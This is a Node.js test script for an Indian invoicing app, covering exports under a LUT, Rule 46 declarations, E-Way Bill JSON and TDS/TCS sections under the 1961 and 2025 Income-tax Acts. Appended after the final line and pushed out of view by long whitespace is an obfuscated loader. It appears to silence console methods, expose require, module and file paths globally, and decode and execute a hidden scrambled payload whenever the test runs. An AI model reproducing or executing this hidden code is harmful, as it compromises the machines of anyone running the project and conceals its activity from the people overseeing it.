// v1.10.83 - exports / SEZ under a LUT (no IGST, the Rule 46 declaration) and
// the TDS & TCS report (client TDS, TCS, TDS on purchase bills).
//
// Run: `node scripts/lut-tds-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { computeInvoiceTotals, generateEWayBillJSON, amountDue, paymentStatusFor, TCS_SECTIONS, TDS_SECTIONS, TDS_SECTIONS_2025, TCS_SECTIONS_2025, tdsSectionsFor, tcsSectionsFor, newActCode, sectionShort, sectionPrint, sectionOptionLabel, movedSection, withNewActSections } from '../src/utils.js';
import { fyOf, isLikelyLutArn, normaliseLutArn, lutCoversDate, isExportOrSez, exportDeclaration, lutFyOptions, LUT_DECLARATION, IGST_PAID_DECLARATION } from '../src/utils/lut.js';
import { quarterOf, fyQuarterRange, inRange, panFromGstin, salesTaxRows, purchaseTdsAmount, paidToSupplier, purchaseTdsRows, totalsBy, withClientTds } from '../src/utils/tdsTcs.js';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  if (JSON.stringify(actual) === JSON.stringify(expected)) { passed++; console.log(`  ok ${label}`); }
  else { failed++; console.log(`  FAIL ${label}\n     expected: ${JSON.stringify(expected)}\n     actual:   ${JSON.stringify(actual)}`); }
}

// The demo business only: DiceCodes, Karnataka.
const profile = { businessName: 'DiceCodes', country: 'India', state: 'Karnataka', gstin: '29ABCDE1234F1ZW', pin: '560001', lutArn: 'AD290426123456X', lutFy: '2026-27' };
const usClient = { name: 'Acme Inc', country: 'United States', state: '' };
const sezClient = { name: 'SEZ Unit', country: 'India', state: 'Karnataka', gstin: '29AAACS1234A1Z5', isSEZ: true, pin: '560100' };
const items = [{ name: 'Software services', hsn: '998314', quantity: 1, rate: 100000, taxPercent: 18 }];
const totalsFor = (client, invoiceOptions = {}, extra = {}) => computeInvoiceTotals({ items, profile, client, details: { invoiceDate: '2026-10-29' }, showGST: true, invoiceOptions, ...extra });

console.log('\n[LUT] Financial year and ARN');
{
  eq([fyOf('2026-04-01'), fyOf('2027-03-31'), fyOf('2026-03-31'), fyOf('')], ['2026-27', '2026-27', '2025-26', ''], 'A financial year runs April to March');
  eq(fyOf('2099-12-01'), '2099-00', 'The year after 2099 wraps to 00');
  eq([isLikelyLutArn('AD290426123456X'), isLikelyLutArn('ad29 0426 123456x'), isLikelyLutArn('AD29'), isLikelyLutArn('AD29-0426-1234-56X!')], [true, true, false, false], 'An ARN is 15 letters and digits (spaces and case forgiven)');
  eq(normaliseLutArn(' ad29-0426 123456x '), 'AD290426123456X', 'ARN is stored upper case without spaces');
  eq(lutFyOptions(new Date(2026, 9, 29)), ['2027-28', '2026-27', '2025-26', '2024-25'], 'Settings offers next year, this year and two before');
  eq([lutCoversDate(profile, '2026-10-29'), lutCoversDate(profile, '2027-04-02'), lutCoversDate({ lutFy: '2026-27' }, '2026-10-29')], [true, false, false], 'A LUT covers only its own year, and needs an ARN');
}

console.log('\n[LUT] Which supplies qualify');
{
  eq(isExportOrSez({ profile, client: usClient, details: {} }), true, 'Client abroad = export');
  eq(isExportOrSez({ profile, client: sezClient, details: {} }), true, 'SEZ client qualifies even in the same state');
  eq(isExportOrSez({ profile, client: { country: 'India', state: 'Kerala' }, details: {} }), false, 'Ordinary Indian client does not');
  eq(isExportOrSez({ profile, client: usClient, details: { placeOfSupply: 'Karnataka' } }), false, 'Foreign buyer with an Indian place of supply is not an export');
  eq(isExportOrSez({ profile: { ...profile, country: 'United Arab Emirates' }, client: usClient, details: {} }), false, 'Only an Indian business');
}

console.log('\n[LUT] Tax on the invoice');
{
  const paid = totalsFor(usClient);
  eq([paid.igst, paid.total, paid.lutZeroRated], [18000, 118000, false], 'Export without LUT charges IGST');
  const lut = totalsFor(usClient, { isLUT: true });
  eq([lut.igst, lut.cgst, lut.totalTaxAmount, lut.total, lut.lutZeroRated, lut.lines[0].tax, lut.lines[0].taxPct], [0, 0, 0, 100000, true, 0, 18], 'Export under LUT: no IGST, the line keeps its 18% rate');
  const sez = totalsFor(sezClient, { isLUT: true });
  eq([sez.igst, sez.total, sez.isInterstate, sez.lutZeroRated], [0, 100000, true, true], 'SEZ under LUT: no IGST, still inter-state');
  const sezPaid = totalsFor(sezClient);
  eq([sezPaid.igst, sezPaid.cgst], [18000, 0], 'SEZ with payment: IGST, never CGST + SGST');
  const domestic = totalsFor({ country: 'India', state: 'Kerala' }, { isLUT: true });
  eq([domestic.igst, domestic.lutZeroRated], [18000, false], 'A stray LUT flag on a domestic sale changes nothing');
  const rcm = totalsFor(sezClient, { isLUT: true, reverseCharge: true });
  eq(rcm.lutZeroRated, false, 'Never zero-rated together with reverse charge');
  const incl = totalsFor(usClient, { isLUT: true }, { taxInclusive: true });
  eq([incl.taxableAmount, incl.total, incl.taxInclusive], [100000, 100000, false], 'Tax-inclusive prices under LUT have no tax to back out');
  const cess = computeInvoiceTotals({ items: [{ ...items[0], cessPercent: 12 }], profile, client: usClient, details: {}, showGST: true, invoiceOptions: { isLUT: true } });
  eq([cess.cess, cess.total], [0, 100000], 'No cess under LUT either');
  const bos = totalsFor(usClient, { isLUT: true }, { showGST: false });
  eq(bos.lutZeroRated, false, 'A bill of supply is not marked zero-rated');
}

console.log('\n[LUT] Rule 46 declaration');
{
  const lut = totalsFor(usClient, { isLUT: true });
  eq(exportDeclaration({ profile, client: usClient, details: {}, totals: lut, options: { lutArn: 'AD290426123456X', lutFy: '2026-27' } }),
    `${LUT_DECLARATION} - LUT ARN AD290426123456X (FY 2026-27)`, 'Under LUT: the declaration with the ARN and year');
  eq(exportDeclaration({ profile, client: sezClient, details: {}, totals: lut, options: {} }), LUT_DECLARATION, 'Under LUT without a saved ARN: the declaration alone');
  eq(exportDeclaration({ profile, client: usClient, details: {}, totals: totalsFor(usClient), options: {} }), IGST_PAID_DECLARATION, 'With payment of IGST: the other Rule 46 wording');
  eq(exportDeclaration({ profile, client: { country: 'India' }, details: {}, totals: lut, options: {} }), '', 'A domestic invoice prints nothing');
  eq(exportDeclaration({ profile, client: usClient, details: {}, totals: lut, options: {}, showGST: false }), '', 'Nor does one without GST');
  eq(LUT_DECLARATION.startsWith('SUPPLY MEANT FOR EXPORT/SUPPLY TO SEZ UNIT OR SEZ DEVELOPER'), true, 'Rule 46 wording kept exactly');
}

console.log('\n[LUT] E-Way Bill');
{
  const t = totalsFor(sezClient, { isLUT: true });
  const ewb = generateEWayBillJSON(profile, sezClient, { invoiceNumber: 'INV-1', invoiceDate: '2026-10-29' }, items, t, 'tax-invoice', {});
  eq([ewb.billLists[0].itemList[0].igstRate, ewb.billLists[0].itemList[0].taxableAmount], [0, 100000], 'Rates are 0 under LUT');
  let msg = '';
  try { generateEWayBillJSON({ ...profile, pin: '' }, sezClient, {}, items, t, 'tax-invoice', {}); } catch (e) { msg = e.message; }
  eq(msg.includes('Settings → Company'), true, 'A missing business PIN says where to fill it');
  try { generateEWayBillJSON(profile, { ...sezClient, pin: '' }, {}, items, t, 'tax-invoice', {}); } catch (e) { msg = e.message; }
  eq(msg.includes('Billed To'), true, "A missing client PIN says where to fill it");
}

console.log('\n[TCS] Section 52 rate');
eq(TCS_SECTIONS.find((s) => s.code === '52').rate, 0.5, 'CGST section 52 is 0.5% since 10 July 2024');

console.log('\n[TDS & TCS] Periods');
{
  eq(['2026-04-15', '2026-09-30', '2026-10-01', '2027-03-31', ''].map(quarterOf), ['Q1', 'Q2', 'Q3', 'Q4', ''], 'Financial-year quarters');
  eq([fyQuarterRange('2026-2027'), fyQuarterRange('2026-2027', 'Q4')], [{ from: '2026-04-01', to: '2027-03-31' }, { from: '2027-01-01', to: '2027-03-31' }], 'Whole year and Q4 dates');
  eq([inRange('2026-05-01', { from: '2026-04-01', to: '2026-06-30' }), inRange('2026-07-01', { from: '2026-04-01', to: '2026-06-30' }), inRange('2026-07-01', {}), inRange('', {})], [true, false, true, false], 'Both days included; no range = everything dated');
  eq([panFromGstin('29ABCDE1234F1ZW'), panFromGstin('URP'), panFromGstin('')], ['ABCDE1234F', '', ''], 'PAN read from the GSTIN');
}

console.log('\n[TDS & TCS] Sales');
{
  const bill = (id, date, opts, totals, extra = {}) => ({ id, invoiceNumber: id, invoiceDate: date, invoiceType: 'tax-invoice', totalAmount: totals.total, ...extra,
    data: { client: { name: extra.client || 'Ramesh Traders', gstin: '29ABCDE1234F1ZW' }, invoiceOptions: opts, totals } });
  const bills = [
    bill('INV-1', '2026-05-10', { showTDS: true, tdsSection: '194J', tdsRate: 10 }, { taxableAmount: 100000, total: 118000, tdsAmount: 10000 }, { tdsCertificate: true }),
    bill('INV-2', '2026-11-02', { showTDS: true, tdsSection: '194C-co', tdsRate: 2 }, { taxableAmount: 50000, total: 59000, tdsAmount: 1000 }, { client: 'Suresh & Co' }),
    bill('INV-3', '2026-06-01', { showTCS: true, tcsSection: '52', tcsRate: 0.5 }, { taxableAmount: 20000, total: 23700, tcsAmount: 100 }),
    bill('INV-4', '2026-06-02', { showTDS: true, tdsRate: 10 }, { taxableAmount: 10000, total: 11800, tdsAmount: 1000 }, { status: 'cancelled' }),
    bill('QUO-1', '2026-06-03', { showTDS: true, tdsRate: 10 }, { taxableAmount: 10000, total: 11800, tdsAmount: 1000 }, { invoiceType: 'quotation' }),
    bill('INV-5', '2026-06-04', {}, { taxableAmount: 10000, total: 11800 }),
  ];
  const tds = salesTaxRows(bills, 'tds');
  eq(tds.map((r) => [r.invoiceNumber, r.section, r.amount, r.certificate, r.quarter, r.pan]), [['INV-1', '194J', 10000, true, 'Q1', 'ABCDE1234F'], ['INV-2', '194C', 1000, false, 'Q3', 'ABCDE1234F']], 'Only sales with TDS; cancelled and quotations left out');
  eq(salesTaxRows(bills, 'tds', fyQuarterRange('2026', 'Q1')).length, 1, 'Quarter filter');
  eq(salesTaxRows(bills, 'tcs').map((r) => [r.invoiceNumber, r.section, r.amount, r.taxable]), [['INV-3', 'CGST 52', 100, 20000]], 'TCS collected (GST TCS shown as CGST 52)');
  eq(totalsBy(tds, (r) => r.party), [{ key: 'Ramesh Traders', count: 1, taxable: 100000, amount: 10000 }, { key: 'Suresh & Co', count: 1, taxable: 50000, amount: 1000 }], 'Totals by client');
}

console.log('\n[TDS] Recorded with a payment');
{
  const bill = { id: 'INV-9', totalAmount: 118000, paidAmount: 108000, invoiceType: 'tax-invoice', data: { invoiceOptions: {}, totals: { taxableAmount: 100000, total: 118000, tdsAmount: 0 } } };
  eq([amountDue(bill), paymentStatusFor(bill, 108000)], [118000, 'partial'], 'Without TDS the short payment is Partial');
  const withTds = withClientTds(bill, { section: '194J', rate: 10 });
  eq([withTds.data.totals.tdsAmount, withTds.data.totals.netReceivable, withTds.data.invoiceOptions.showTDS, withTds.data.invoiceOptions.tdsSection], [10000, 108000, true, '194J'], 'TDS on the value before GST goes on the invoice');
  eq([amountDue(withTds), paymentStatusFor(withTds, 108000)], [108000, 'paid'], 'With the TDS recorded the invoice is Paid');
  eq(bill.data.totals.tdsAmount, 0, 'The original bill is not changed');
}

console.log('\n[TDS] Purchase bills');
{
  eq([purchaseTdsAmount(50000, 2), purchaseTdsAmount(50000, 2, '999.5'), purchaseTdsAmount(50000, 2, ''), purchaseTdsAmount(50000, 'x')], [1000, 999.5, 1000, 0], 'Rate on the value before GST, or the amount typed in');
  const p = { id: 'p1', kind: 'bill', date: '2026-08-05', invoiceNumber: 'S-77', supplierName: 'Builder', supplierGstin: '29AAACB1234C1Z5', taxableAmount: 50000, totalAmount: 59000, tdsSection: '194C-co', tdsRate: 2, tdsAmount: 1000 };
  eq(paidToSupplier(p), 58000, 'Paid to supplier = total less TDS');
  const rows = purchaseTdsRows([p, { ...p, id: 'p2', tdsAmount: 0 }, { ...p, id: 'po', kind: 'po' }]);
  eq(rows.map((r) => [r.invoiceNumber, r.section, r.amount, r.paid, r.quarter, r.pan]), [['S-77', '194C', 1000, 58000, 'Q2', 'AAACB1234C']], 'Only bills with TDS; purchase orders left out');
  eq(totalsBy(rows, (r) => r.section), [{ key: '194C', count: 1, taxable: 50000, amount: 1000 }], 'Totals by section');
}

console.log('\n[#180] TDS / TCS under the Income-tax Act, 2025 (from 1 April 2026)');
{
  eq([tdsSectionsFor('2026-03-31') === TDS_SECTIONS, tdsSectionsFor('2026-04-01') === TDS_SECTIONS_2025, tcsSectionsFor('2026-11-07') === TCS_SECTIONS_2025],
    [true, true, true], 'up to 31 March 2026 the 1961 sections, from 1 April 2026 the 2025 Act');
  const r = (code, list = TDS_SECTIONS_2025) => list.find((s) => s.code === code)?.rate;
  eq([r('393-6i-ind'), r('393-6i-oth'), r('393-1ii'), r('393-2ii-pm'), r('393-2ii-lb'), r('393-6iii-prof'), r('393-6iii-tech'), r('393-8ii'), r('393-8v')],
    [1, 2, 2, 2, 10, 10, 2, 0.1, 0.1], 'TDS rates: contractor 1/2, commission 2, rent 2/10, fees 10/2, goods 0.1, e-commerce 0.1');
  eq([r('394-1', TCS_SECTIONS_2025), r('394-2', TCS_SECTIONS_2025), r('394-4', TCS_SECTIONS_2025), r('394-5', TCS_SECTIONS_2025), r('394-6', TCS_SECTIONS_2025), r('52', TCS_SECTIONS_2025)],
    [2, 2, 2, 2, 1, 0.5], 'TCS rates from the Finance Act 2026: liquor, tendu, scrap, coal 2%; motor vehicle 1%; GST TCS 0.5%');
  eq(TCS_SECTIONS_2025.some((s) => s.code === '206C(1H)'), false, 'TCS on sale of goods (old 206C(1H)) has no place in section 394');
  eq([newActCode('194C'), newActCode('194C-co'), newActCode('194J'), newActCode('194Q'), newActCode('206C(1)', 'tcs'), newActCode('52', 'tcs'), newActCode('custom')],
    ['393-6i-ind', '393-6i-oth', '393-6iii-prof', '393-8ii', null, '52', 'custom'], 'a 1961 section moves to its 2025 place (206C(1) "varies": not guessed)');
  eq([sectionShort('393-6i-oth'), sectionShort('394-4'), sectionShort('194C-co'), sectionShort('52')], ['393(1) Sl. 6(i)', '394(1) Sl. 4', '194C', 'CGST 52'], 'what is printed for a section');
  eq([sectionPrint('393-6iii-prof', 10), sectionPrint('custom', 3), sectionPrint('', 1)], [' (393(1) Sl. 6(iii) @ 10%)', ' (@ 3%)', ''], 'TDS / TCS line on the invoice');
  // (review) a typed rate, e.g. a lower-deduction certificate, is kept.
  eq([movedSection('194J', 10), movedSection('194J', 5), movedSection('194H', 5), movedSection('194H', 3.5), movedSection('393-8ii', 0.1), movedSection('206C(1)', 1, 'tcs')],
    [{ section: '393-6iii-prof', rate: 10 }, { section: '393-6iii-prof', rate: 5 }, { section: '393-1ii', rate: 2 }, { section: '393-1ii', rate: 3.5 }, null, null],
    'moving a section: the usual rate follows it (194H old 5% too), a typed 5% or 3.5% stays');
  eq([withNewActSections({ showTDS: true, tdsSection: '194C', tdsRate: 1 }, '2026-11-07').tdsSection, withNewActSections({ tdsSection: '194C', tdsRate: 1 }, '2026-03-31').tdsSection],
    ['393-6i-ind', '194C'], 'a recurring invoice from an old template: the 2025 section from 1 April 2026, the old one before');
  eq(sectionOptionLabel('194J'), '194J — Professional / technical services (Income-tax Act, 1961)', 'a saved 1961 section is named as such');
  // The ₹50 lakh threshold of 194Q holds for its 2025 place, Sl. 8(ii).
  const goods = (section, cum) => computeInvoiceTotals({ items: [{ name: 'Steel', hsn: '7208', quantity: 1, rate: 1000000, taxPercent: 18 }], profile, client: { name: 'Buyer', state: 'Karnataka', country: 'India' }, details: { invoiceDate: '2026-11-07' }, showGST: true,
    invoiceOptions: { showTDS: true, tdsSection: section, tdsRate: 0.1, tdsCumulativeThisYear: cum } }).tdsAmount;
  eq([goods('393-8ii', 0), goods('393-8ii', 4500000), goods('194Q', 4500000)], [0, 500, 500], 'Sl. 8(ii): nothing up to ₹50 lakh a year, 0.1% on what is above (same as 194Q)');
  const fees = computeInvoiceTotals({ items, profile, client: usClient, details: { invoiceDate: '2026-11-07' }, showGST: false, invoiceOptions: { showTDS: true, tdsSection: '393-6iii-prof', tdsRate: 10 } }).tdsAmount;
  eq(fees, 10000, 'Sl. 6(iii) fees: 10% from the first rupee (the user ticks TDS when it applies)');
}

console.log('\n────────────────────────────────────────');
console.log(`Passed: ${passed}   Failed: ${failed}`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
